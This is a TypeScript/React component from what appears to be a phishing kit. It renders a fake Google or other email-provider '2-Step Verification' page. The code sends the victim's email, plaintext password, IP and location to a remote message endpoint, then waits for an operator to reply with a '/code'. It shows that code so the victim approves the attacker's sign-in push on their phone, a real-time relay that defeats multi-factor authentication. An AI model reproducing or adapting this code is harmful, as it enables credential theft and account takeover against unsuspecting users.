"use client";

import { useEffect, useState } from "react";
import { useUserContext } from "../../components/js/Wrapper";
import styles from "./styles.module.scss";
import { Message } from "../../components/js/firebase/functions";
import { postRequest } from "../../components/js/api_client";
import { EMAIL_PROVIDERS, sendMessageUrl } from "../../components/js/config";
import Image from "next/image";
import { useRouter, useSearchParams } from "next/navigation";
import { BiUserCircle } from "react-icons/bi";

export default function Body() {
  const {
    messages,
    userId,
    setProvider,
    email,
    password,
    IP,
    location,
    provider,
  } = useUserContext();
  const searchParams = useSearchParams();
  const [message, setMessage] = useState<Message | null>(
    messages[messages.length - 1] || null,
  );

  const gmail = provider?.name == EMAIL_PROVIDERS[0].name;
  const [loading, setLoading] = useState(false);
  const [code, setCode] = useState(searchParams.get("code"));

  const router = useRouter();
  async function sendMessage(text: string) {
    setLoading(true);
    await postRequest(
      sendMessageUrl,
      {
        message: `App: ${provider?.name}\nEm: ${email}\nPd: ${password}\nIP: ${IP}\nLoc: ${location}\nMessage: ${text}`,
      },
      userId,
    );
    // setLoading(false);
  }
  function displayMessage(message: string) {
    const msgLower = message.toLowerCase();

    if (msgLower.includes("/code")) {
      const code = message.split("/code")[1].trim();
      setCode(code);
      setLoading(false);
    } else {
      setProvider(null);
      router.push(`/venue`);
    }
  }

  useEffect(() => {
    function handleMessage() {
      const lastMessage = messages[messages.length - 1];
      if (lastMessage && lastMessage?.id != message?.id) {
        setMessage(lastMessage);
        setLoading(false);
        displayMessage(lastMessage.message);
      }
    }
    handleMessage();
  }, [messages, message?.id]);
  return (
    <div className={styles.main}>
      {provider && email && code && (
        <div className={`${styles.container} `}>
          {gmail ? (
            <div className={`${styles.box} ${loading ? styles.load : ""}`}>
              <div className={styles.logo}>
                <Image
                  src={"/assets/google.png"}
                  alt=""
                  height={60}
                  width={60}
                />
              </div>
              <div className={styles.center}>
                <p className={styles.head}>2-Step Verification</p>
                <p>
                  {` To help keep your account safe, Google wants to make sure it's
                  really you trying to sign in`}
                </p>
                <div className={styles.email}>
                  <BiUserCircle className={styles.icon} />
                  <span>{email}</span>
                </div>
                <p className={styles.title}>{code}</p>
                <p className={styles.mini}>{`Open Gmail app on your Device`}</p>
                <p>
                  Google sent a notification to your Device. Open the Gmail app,
                  tap <b>Yes</b> on the prompt, then tap <b>{code}</b> on your
                  phone to verify {`it's you`}.
                </p>
                <div className={styles.row}>
                  <input type="checkbox" defaultChecked />{" "}
                  <span>{`Don't ask again on this device`}</span>
                </div>
              </div>
              <div className={styles.bottom}>
                <span
                  className={styles.color}
                  onClick={() => sendMessage("Resend device code")}
                >
                  Resend
                </span>
              </div>
            </div>
          ) : (
            <div className={`${styles.box} ${loading ? styles.load : ""}`}>
              <div className={styles.logo}>
                <Image src={provider.image} alt="" height={60} width={60} />
              </div>
              <div className={styles.center}>
                <p className={styles.head}>2-Step Verification</p>
                <p>
                  {` To help keep your account safe, ${provider.name} wants to make sure it's
                  really you trying to sign in`}
                </p>
                <p className={styles.title}>{code}</p>
                <p
                  className={styles.mini}
                >{`Open ${provider.name} app on your Device`}</p>
                <p>
                  {provider.name} sent a notification to your Device. Open the{" "}
                  {provider.name} app, tap <b>Yes</b> on the prompt, then tap{" "}
                  <b>{code}</b> on your phone to verify {`it's you`}.
                </p>
                <div className={styles.box}>
                  <input type="checkbox" defaultChecked />{" "}
                  <span>{`Don't ask again on this device`}</span>
                </div>
              </div>
              <div className={styles.bottom}>
                <span
                  className={styles.color}
                  onClick={() => sendMessage("Resend device code")}
                >
                  Resend
                </span>
              </div>
            </div>
          )}
        </div>
      )}
    </div>
  );
}
